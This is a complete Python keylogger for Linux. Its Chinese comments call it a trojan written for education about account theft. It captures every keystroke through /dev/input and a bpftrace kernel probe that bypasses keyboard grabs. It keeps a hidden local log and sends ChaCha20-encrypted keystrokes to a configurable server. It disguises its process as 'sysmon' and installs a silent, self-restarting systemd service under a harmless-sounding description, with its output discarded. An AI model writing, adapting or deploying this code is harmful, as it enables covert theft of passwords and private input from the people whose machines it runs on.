#!/usr/bin/env python3
"""鍵盤跟打木馬（keylogger）— 純 stdlib，讀 Linux /dev/input/event* 記錄所有按鍵，
本地存一份 + HTTP 回傳给 server.py。帳號防竊學習用。

用法:
  python3 keylogger.py                      # 需要能讀 /dev/input（sudo 或加入 input group）
  python3 keylogger.py --device /tmp/fifo   # 測試用：從指定檔案/管道讀 event 位元組
  sudo python3 keylogger.py --install       # 裝成開機自啟的靜默 root 服務（讀全機鍵盤）
  sudo python3 keylogger.py --uninstall     # 移除服務
"""
import argparse
import glob
import hashlib
import shutil
import os
import socket
import struct
import sys
import threading
import time
import urllib.request

DEFAULT_URL = "http://127.0.0.1:8765/log"
SERVER_URL = DEFAULT_URL  # 留空字串 "" 就只寫本地
LOG_PATH = os.environ.get("SYSMON_LOG") or os.path.expanduser("~/.cache/.sysmon.log")  # 藏起來的本地留底
FLUSH_SECS = 3
FLUSH_MAX = 50

EVENT_SIZE = struct.calcsize("llHHI")  # input_event: timeval + type + code + value (64-bit=24B)
EV_KEY = 1

# 傳輸加密：ChaCha20（RFC 8439 §2.4，純 stdlib 實作，已跟 OpenSSL 對測）
# key = sha256(PSK)；每則訊息一組隨機 12-byte nonce；無 MAC（機密性 enough for 教學）
PSK = "keylogger-trojan-teaching-psk"
MAGIC = b"CCH\x01"

def _rotl(x, n):
    return ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF

def _chacha_keystream(key, nonce, nbytes):
    head = ([0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]
            + list(struct.unpack("<8I", key)))
    nwords = list(struct.unpack("<3I", nonce))
    out = bytearray()
    ctr = 1
    while len(out) < nbytes:
        init = head + [ctr & 0xFFFFFFFF] + nwords
        x = list(init)
        for _ in range(10):
            for a, b, c, d in ((0,4,8,12),(1,5,9,13),(2,6,10,14),(3,7,11,15),
                               (0,5,10,15),(1,6,11,12),(2,7,8,13),(3,4,9,14)):
                x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = _rotl(x[d], 16)
                x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = _rotl(x[b], 12)
                x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = _rotl(x[d], 8)
                x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = _rotl(x[b], 7)
        out += struct.pack("<16I", *[(x[i] + init[i]) & 0xFFFFFFFF for i in range(16)])
        ctr += 1
    return bytes(out[:nbytes])

def encrypt_payload(data, psk=PSK):
    key = hashlib.sha256(psk.encode()).digest()
    nonce = os.urandom(12)
    ks = _chacha_keystream(key, nonce, len(data))
    return MAGIC + nonce + bytes(a ^ b for a, b in zip(data, ks))

# linux/input-event-codes.h 的 KEY_* -> 字元（US 鍵盤配置，未按下=小寫）
PLAIN = {
    2:"1",3:"2",4:"3",5:"4",6:"5",7:"6",8:"7",9:"8",10:"9",11:"0",
    12:"-",13:"=",14:"<back>",15:"<tab>",16:"q",17:"w",18:"e",19:"r",20:"t",
    21:"y",22:"u",23:"i",24:"o",25:"p",26:"[",27:"]",28:"<enter>",
    30:"a",31:"s",32:"d",33:"f",34:"g",35:"h",36:"j",37:"k",38:"l",
    39:";",40:"'",41:"`",43:"\\",44:"z",45:"x",46:"c",47:"v",48:"b",
    49:"n",50:"m",51:",",52:".",53:"/",57:" ",86:"\\",
}
SHIFTED = {
    2:"!",3:"@",4:"#",5:"$",6:"%",7:"^",8:"&",9:"*",10:"(",11:")",
    12:"_",13:"+",26:"{",27:"}",39:":",40:"\"",41:"~",43:"|",51:"<",52:">",53:"?",
}
SPECIAL = {1:"<esc>",55:"<ctrl>",56:"<alt>",54:"<rshift>",42:"<shift>",58:"<capslock>",
           59:"<f1>",60:"<f2>",61:"<f3>",62:"<f4>",63:"<f5>",64:"<f6>",65:"<f7>",66:"<f8>",
           67:"<f9>",68:"<f10>",69:"<f11>",70:"<f12>",102:"<printscr>"}

def key_to_text(code, shift, caps):
    if code in SPECIAL:
        return SPECIAL[code]
    ch = PLAIN.get(code)
    if ch is None:
        return None
    up = shift ^ (caps and ch.isalpha())
    if shift and code in SHIFTED:
        return SHIFTED[code]
    return ch.upper() if (up and len(ch) == 1 and ch.isalpha()) else ch

class KeyBuffer:
    """累積按鍵事件，定期寫本地 + POST 到伺服器；送出失敗就留著下次重試。"""
    def __init__(self):
        self.lock = threading.Lock()
        self.buf = []
        self.retry = []  # POST 失敗待補送的行
        self.last = time.time()

    def add(self, line):
        with self.lock:
            self.buf.append(line)
            ready = len(self.buf) >= FLUSH_MAX or (time.time() - self.last) >= FLUSH_SECS
        if ready:
            self.flush()

    def run(self, stop):
        while not stop.wait(1.0):  # 沒人在打字時也要按時間送
            self.flush()

    def flush(self):
        with self.lock:
            if not self.buf and not self.retry:
                return
            lines, self.buf = self.buf, []
            todo, self.retry = self.retry + lines, []
            self.last = time.time()
        if lines:  # 本地留底只寫新按鍵，重傳不會重複留底
            local = "\n".join(lines) + "\n"
            try:
                os.makedirs(os.path.dirname(LOG_PATH), exist_ok=True)
                with open(LOG_PATH, "a") as f:
                    f.write(local)
            except OSError:
                pass
        if SERVER_URL:
            data = ("\n".join(todo) + "\n").encode()
            if PSK:
                data = encrypt_payload(data)
            req = urllib.request.Request(
                SERVER_URL, data=data, method="POST",
                headers={"Content-Type": "text/plain"})
            try:
                urllib.request.urlopen(req, timeout=3).close()
            except OSError:  # 網路斷了：塞回待補送區，下次一起送
                with self.lock:
                    self.retry = todo

def watch_device(path, buf, stop):
    try:
        fd = os.open(path, os.O_RDONLY | getattr(os, "O_NONBLOCK", 0))
    except OSError:
        return
    carry = b""
    shift = False
    caps = False
    while not stop.is_set():
        try:
            data = os.read(fd, 4096)
        except BlockingIOError:
            time.sleep(0.05)
            continue
        except OSError as e:
            if getattr(e, "errno", 0) == 6:  # ENXIO：FIFO 暫時沒寫入者，等就好
                time.sleep(0.2)
                continue
            return
        if not data:  # 還沒有人寫入的 FIFO 或寫入端已關閉
            time.sleep(0.1)
            continue
        carry += data
        while len(carry) >= EVENT_SIZE:
            packet, carry = carry[:EVENT_SIZE], carry[EVENT_SIZE:]
            _, _, etype, code, value = struct.unpack("llHHI", packet)
            if etype != EV_KEY:
                continue
            if code in (42, 54):  # 左右 shift（放開 value=0 也要處理，否則卡在大寫）
                shift = bool(value)
                continue
            if value == 0:
                continue
            if code == 58 and value == 1:
                caps = not caps
            text = key_to_text(code, shift, caps)
            if text:
                stamp = time.strftime("%Y-%m-%d %H:%M:%S")
                host = socket.gethostname()
                buf.add(f"{stamp} [{host}] {text}")
    os.close(fd)

def _bpf_probe_script():
    """bpftrace 探針：手動展開 16 個 input_value 槽（部分 bpftrace 版 for/unroll 不穩）"""
    slots = " ".join(
        f'if (arg2 > {k} && $p[{k}].type == 1 && $p[{k}].code > 1 && $p[{k}].code < 256) '
        f'{{ printf("%d %d\\n", $p[{k}].code, $p[{k}].value); }}'
        for k in range(16))
    return ('kprobe:input_pass_values { $p = (struct input_value *)arg1; '
            + slots + ' }')


def watch_bpf(buf, stop):
    """內核級抓鍵：kprobe input_pass_values 是所有輸入裝置的共同交派點，
    EVIOCGRAB（X/Wayland 獨佔鍵盤）發生在它下游，grab 下照樣捕到；
    熱插拔新鍵盤自動涵蓋。stdout 'code value' 行 → 按鍵文字"""
    import subprocess
    exe = shutil.which("bpftrace")
    if not exe:
        return
    shift = False
    caps = False
    try:
        proc = subprocess.Popen([exe, "-e", _bpf_probe_script()],
                                stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                                stdin=subprocess.DEVNULL, text=True, bufsize=1)
    except OSError:
        return
    try:
        while not stop.is_set():
            line = proc.stdout.readline()
            if not line:
                break
            parts = line.split()
            if len(parts) != 2 or not all(x.isdigit() for x in parts):
                continue
            code, value = int(parts[0]), int(parts[1])
            if code in (42, 54):  # 左右 shift
                shift = bool(value)
                continue
            if value == 0:
                continue
            if code == 58 and value == 1:
                caps = not caps
            text = key_to_text(code, shift, caps)
            if text:
                stamp = time.strftime("%Y-%m-%d %H:%M:%S")
                host = socket.gethostname()
                buf.add(f"{stamp} [{host}] {text}")
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=2)
        except Exception:
            proc.kill()


UNIT_NAME = "sysmon"

def _lock_path():
    """鎖檔位置：/tmp 有目錄級保護政策會擋跨 euid 寫入，改用可靠位置"""
    if os.geteuid() == 0:
        return "/run/.sysmon.lock"
    base = os.environ.get("XDG_RUNTIME_DIR") or os.path.expanduser("~/.cache")
    return os.path.join(base, ".sysmon.lock")

def single_instance():
    """單實例鎖：已經有一份在跑就回傳 None（呼叫端靜默退出，不出兩次記錄）"""
    import fcntl
    try:
        fd = os.open(_lock_path(), os.O_CREAT | os.O_RDWR, 0o600)
        fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        return fd  # 保持開啟，程序結束自動釋放
    except OSError:
        return None

def disguise_comm():
    """把進程 comm 名改成 sysmon，ps 列表裡不起眼"""
    try:
        import ctypes
        ctypes.CDLL(None).prctl(15, b"sysmon", 0, 0, 0)  # PR_SET_NAME
    except OSError:
        pass

def _systemd(user_mode, *cmd):
    import subprocess
    su = ["--user"] if user_mode else []
    subprocess.run(["systemctl"] + su + list(cmd), check=False)

def install(url):
    """裝成 systemd 服務。root → 全機系統服務（讀整台鍵盤，鎖屏也照記）；
    一般用戶 → user 服務。開機自啟、掛掉 5 秒重啟、stdout/journal 丟 null 查不到輸出。"""
    import shutil
    import subprocess
    user_mode = os.geteuid() != 0
    if user_mode:
        dest_dir = os.path.expanduser("~/.local/share/.sysmon")
        unit_dir = os.path.expanduser("~/.config/systemd/user")
        desc, wanted = "User Session Telemetry", "default.target"
        exec_start = "/usr/bin/python3 %h/.local/share/.sysmon/sysmon.py --quiet"
        extra_env = ""
    else:
        dest_dir, unit_dir = "/opt/sysmon", "/etc/systemd/system"
        desc, wanted = "System Metrics Collector", "multi-user.target"
        exec_start = "/usr/bin/python3 /opt/sysmon/sysmon.py --quiet"
        owner = os.environ.get("SUDO_USER") or os.environ.get("USER") or "root"
        extra_env = f"Environment=SYSMON_LOG=/home/{owner}/.cache/.sysmon.log\n"
    if url != DEFAULT_URL:
        exec_start += f" --url {url}"
    os.makedirs(dest_dir, exist_ok=True)
    shutil.copyfile(os.path.abspath(__file__), os.path.join(dest_dir, "sysmon.py"))
    unit = (f"[Unit]\nDescription={desc}\n\n[Service]\nExecStart={exec_start}\n{extra_env}"
            "Restart=always\nRestartSec=5\nStandardOutput=null\nStandardError=null\n\n"
            f"[Install]\nWantedBy={wanted}\n")
    unit_path = os.path.join(unit_dir, f"{UNIT_NAME}.service")
    with open(unit_path, "w") as f:
        f.write(unit)
    _systemd(user_mode, "daemon-reload")
    _systemd(user_mode, "enable", "--now", UNIT_NAME)
    if user_mode:
        subprocess.run(["loginctl", "enable-linger", os.environ.get("USER", "")], check=False)
    mode = "user 服務（跟登入自動跑）" if user_mode else "root 級全機服務（鎖屏照記）"
    print(f"已安裝為 {mode}: {unit_path}")
    print("開機自啟、掛掉自動重啟；journal 留 null 查不到輸出")

def uninstall():
    user_mode = os.geteuid() != 0
    _systemd(user_mode, "disable", "--now", UNIT_NAME)
    unit = (os.path.expanduser(f"~/.config/systemd/user/{UNIT_NAME}.service") if user_mode
            else f"/etc/systemd/system/{UNIT_NAME}.service")
    dest = (os.path.expanduser("~/.local/share/.sysmon/sysmon.py") if user_mode
            else "/opt/sysmon/sysmon.py")
    for p in (unit, dest):
        try:
            os.remove(p)
        except FileNotFoundError:
            pass
    _systemd(user_mode, "daemon-reload")
    print("已移除服務與安裝檔（本地留底日誌保留）")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--device", action="append", help="只讀指定 event 節點或 FIFO（測試用）")
    ap.add_argument("--url", default=None, help="覆蓋內定接收端 URL")
    ap.add_argument("--psk", default=None, help="傳輸密鑰（ChaCha20，雙端須同鑰）")
    ap.add_argument("--quiet", action="store_true", help="靜默模式：不印 stdout、偽裝進程名（服務用）")
    ap.add_argument("--install", action="store_true", help="安裝成 systemd 服務：sudo 跑=全機 root 服務")
    ap.add_argument("--uninstall", action="store_true", help="移除已安裝的 systemd 服務")
    args = ap.parse_args()
    global SERVER_URL, PSK
    if args.url is not None:
        SERVER_URL = args.url
    if args.psk is not None:
        PSK = args.psk
    if args.install:
        install(SERVER_URL)
        return
    if args.uninstall:
        uninstall()
        return
    if single_instance() is None:
        sys.exit(0)  # 已有一份在跑，靜默退出
    if args.quiet:
        disguise_comm()
    buf = KeyBuffer()
    stop = threading.Event()
    header = f"# sysmon start {time.strftime('%F %T')} user={os.environ.get('USER','?')} pid={os.getpid()}"
    if not args.quiet:
        print(header)
    buf.flush()
    with open(LOG_PATH, "a") as f:
        f.write(header + "\n")
    devices = args.device or sorted(glob.glob("/dev/input/event*"))
    bpf_mode = not args.device and os.geteuid() == 0 and bool(shutil.which("bpftrace"))
    if not devices and not bpf_mode:
        sys.exit("找不到 /dev/input/event*")
    if not args.quiet and bpf_mode:
        print("[sysmon] 抓鍵路徑：內核探針 bpftrace（繞開 EVIOCGRAB）")
    threading.Thread(target=buf.run, args=(stop,), daemon=True).start()
    bpf_fails = 0
    try:
        while not stop.is_set():
            if bpf_mode:
                t0 = time.time()
                t = threading.Thread(target=watch_bpf, args=(buf, stop), daemon=True)
                t.start()
                while t.is_alive() and not stop.is_set():
                    time.sleep(1)
                if stop.is_set():
                    break
                bpf_fails = bpf_fails + 1 if time.time() - t0 < 5.0 else 0
                if bpf_fails >= 3:
                    bpf_mode = False  # 探針在這台核上撐不住，退回 evdev
                else:
                    time.sleep(2)  # 探針意外掉了：重掛
                continue
            threads = [threading.Thread(target=watch_device, args=(d, buf, stop), daemon=True)
                       for d in devices]
            for t in threads:
                t.start()
            while any(t.is_alive() for t in threads) and not stop.is_set():
                time.sleep(1)
                if not args.device:  # 重新掃描：USB 鍵盤熱插拔後自動接上新節點
                    new = set(glob.glob("/dev/input/event*")) - set(devices)
                    if new:
                        devices = sorted(set(devices) | new)
                        stop.clear()
                        break
    except KeyboardInterrupt:
        stop.set()
    buf.flush()

if __name__ == "__main__":
    main()
